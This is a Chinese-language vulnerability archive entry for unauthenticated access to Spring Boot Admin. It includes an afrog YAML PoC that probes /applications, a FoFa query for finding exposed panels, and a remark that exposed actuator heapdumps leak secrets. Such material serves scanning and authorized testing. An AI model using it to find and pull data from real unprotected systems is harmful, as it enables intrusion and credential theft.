---
title: 'springboot-admin-unauth: Spring boot Admin unauth'
cve: ''
severity: 高危
type: ''
vendor: spring
product: Spring Boot Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/springboot-admin-unauth.yaml
biupoc_url: https://poc.biu.life/ti/9rU_vwAO4msVEZMxm_ELeUeY59DIQ4YszKDW9gw6DIkfxhekqeGXqysT88BgQNr-KtqD9Shm7ryr6PyrUg
references:
- https://github.com/Exrick/xboot/issues/72
- https://docs.spring-boot-admin.com/4.0.4/docs/security/
- https://stackoverflow.com/questions/42648060/unauthorized-in-spring-boot-admin
- https://www.baeldung.com/spring-boot-admin
- https://nvd.nist.gov/vuln/detail/CVE-2025-8525
- https://github.com/codecentric/spring-boot-admin
- https://www.vogella.com/tutorials/SpringBootAdmin/article.html
- https://docs.spring-boot-admin.com/3.4.1/security.html
- https://github.com/codecentric/spring-boot-admin/issues/192
- https://cve.imfht.com/detail/CVE-2025-8525?lang=en
---

# springboot-admin-unauth: Spring boot Admin unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9rU_vwAO4msVEZMxm_ELeUeY59DIQ4YszKDW9gw6DIkfxhekqeGXqysT88BgQNr-KtqD9Shm7ryr6PyrUg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring Boot Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Spring Boot Admin是一个监控和管理的源软件，能够将 Actuator 中的信息进行界面化的展示，也可以监控所有 Spring Boot 应用的健康状况，提供实时警报功能。未授权可获取到actuator下端点信息，包括heapdump转储文件（heapdump中可获取大量敏感信息）以及诸多内网地址信息等。FoFa:title=="Spring Boot Admin"

## PoC

```yaml
id: springboot-admin-unauth

info:
    name: Spring boot Admin unauth
    author: li1u (https://huclilu.github.io/)
    severity: high
    verified: true
    description: |
     Spring Boot Admin是一个监控和管理的源软件，能够将 Actuator 中的信息进行界面化的展示，也可以监控所有 Spring Boot 应用的健康状况，提供实时警报功能。
     未授权可获取到actuator下端点信息，包括heapdump转储文件（heapdump中可获取大量敏感信息）以及诸多内网地址信息等。
     FoFa:title=="Spring Boot Admin"
    created: 2023/05/27

rules:
    r0:
        request:
            method: GET
            path: /applications
        expression: |
            response.status == 200 && 
            response.content_type.contains("application/json") &&
            response.body.bcontains(b'"name":') && 
            response.body.bcontains(b'"buildVersion":') && 
            response.body.bcontains(b'"status":') && 
            response.body.bcontains(b'"instances":')
expression: r0()
```

独立文件：[`pocs/2025/2025_springboot-admin-unauth-spring-boot-admin-unauth.yaml`](../../pocs/2025/2025_springboot-admin-unauth-spring-boot-admin-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/springboot-admin-unauth.yaml
- https://github.com/Exrick/xboot/issues/72
- https://docs.spring-boot-admin.com/4.0.4/docs/security/
- https://stackoverflow.com/questions/42648060/unauthorized-in-spring-boot-admin
- https://www.baeldung.com/spring-boot-admin
- https://nvd.nist.gov/vuln/detail/CVE-2025-8525
- https://github.com/codecentric/spring-boot-admin
- https://www.vogella.com/tutorials/SpringBootAdmin/article.html
- https://docs.spring-boot-admin.com/3.4.1/security.html
- https://github.com/codecentric/spring-boot-admin/issues/192
- https://cve.imfht.com/detail/CVE-2025-8525?lang=en
